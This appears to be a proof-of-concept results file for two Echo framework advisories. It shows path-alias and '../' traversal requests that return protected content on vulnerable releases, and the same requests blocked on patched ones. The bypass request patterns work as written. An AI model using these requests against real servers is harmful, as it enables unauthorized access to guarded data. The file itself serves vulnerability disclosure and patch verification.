# PoC results

Each line: protected path (guarded) vs. alias path, then the verdict. `PRIVATE_MARKER` is the
secret content the guard is supposed to protect.

## Vulnerable releases (Echo v5.4.6 and v4.16.5, same output on both)

```
[A1 e.Static + auth group]  GET /assets/admin/private.txt -> 401 | GET /assetsadmin/private.txt -> 200 "PRIVATE_MARKER" => BYPASS
[A1 e.Static + guard route] GET /assets/admin/private.txt -> 403 | GET /assetsadmin/private.txt -> 200 "PRIVATE_MARKER" => BYPASS
[B1 Proxy Rewrite]          GET /api/admin/secret -> 401        | GET /api/x/../admin/secret -> 200 "PRIVATE_MARKER ..." => BYPASS
```

A1 = GHSA-76qj-xf66-r429, B1 = GHSA-w5j2-g3fc-pwr6.

## Patched releases (v5.4.7 and v4.16.6, same output on both)

```
[A1 e.Static + auth group]  alias -> 404 => blocked
[A1 e.Static + guard route] alias -> 404 => blocked
[B1 Proxy Rewrite]          alias -> 400 => blocked
```
